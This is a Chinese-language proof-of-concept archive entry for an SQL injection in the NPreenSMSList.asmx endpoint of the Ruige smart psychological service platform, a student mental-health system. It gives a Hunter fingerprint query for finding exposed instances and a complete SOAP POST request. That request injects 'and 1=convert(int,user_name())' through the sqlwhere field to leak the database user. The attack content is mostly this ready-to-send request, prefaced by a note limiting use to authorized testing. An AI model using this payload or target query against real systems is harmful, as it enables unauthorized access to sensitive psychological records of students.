---
title: 瑞格智慧心理服务平台NPreenSMSList.asmx存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 瑞格智慧心理服务平台
published: '2024-10-26'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8368.html
biupoc_url: https://poc.biu.life/ti/OvtzvH6ID86HNMHHy8THnYfjopVxic91LO7n5hkQ6n0qEvobEr2Q9VKOO5wKNRyDGkSfZdZOK7l0f3FPS1vDf7QcrjN4TQyYfrRH9wzs6ROaIdVRxGAtumjz42gWsgiN
references: []
---

# 瑞格智慧心理服务平台NPreenSMSList.asmx存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OvtzvH6ID86HNMHHy8THnYfjopVxic91LO7n5hkQ6n0qEvobEr2Q9VKOO5wKNRyDGkSfZdZOK7l0f3FPS1vDf7QcrjN4TQyYfrRH9wzs6ROaIdVRxGAtumjz42gWsgiN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：瑞格智慧心理服务平台
- **收录日期**：2024-10-26
- **PoC 状态**：Public

## 描述

瑞格智慧心理服务平台是一个提供心理健康教育和管理的在线平台。它专注于学生的心理成长，提供多种心理健康服务。瑞格智慧心理服务平台NPreenSMSList.asmx存在sql注入漏洞，允许攻击者通过恶意构造的SQL语句操控数据库，从而导致数据泄露、篡改或破坏，严重威胁系统安全。

## PoC

```http
# 瑞格智慧心理服务平台NPreenSMSList.asmx存在sql注入漏洞



瑞格智慧心理服务平台NPreenSMSList.asmx存在sql注入漏洞，允许攻击者通过恶意构造的SQL语句操控数据库，从而导致数据泄露、篡改或破坏，严重威胁系统安全。



## hunter



```javascript

web.body="瑞格智慧心理服务平台"

```



## poc



```javascript

POST /NPreenManage/NPreenSMSList.asmx HTTP/1.1

Host: 

Content-Type: text/xml; charset=utf-8

Content-Length: length

SOAPAction: "RuiGe.WebUi.NPreenSMS/Seach"



<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

  <soap:Body>

    <Seach xmlns="RuiGe.WebUi.NPreenSMS">

      <sqlwhere>and 1=convert(int,user_name())</sqlwhere>

    </Seach>

  </soap:Body>

</soap:Envelope>

```



![image-20241020214327143](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202410202143216.png)
```

独立文件：[`pocs/2024/2024_瑞格智慧心理服务平台npreensmslist-asmx存在sql注入漏洞.http`](../../pocs/2024/2024_瑞格智慧心理服务平台npreensmslist-asmx存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8368.html
- 无
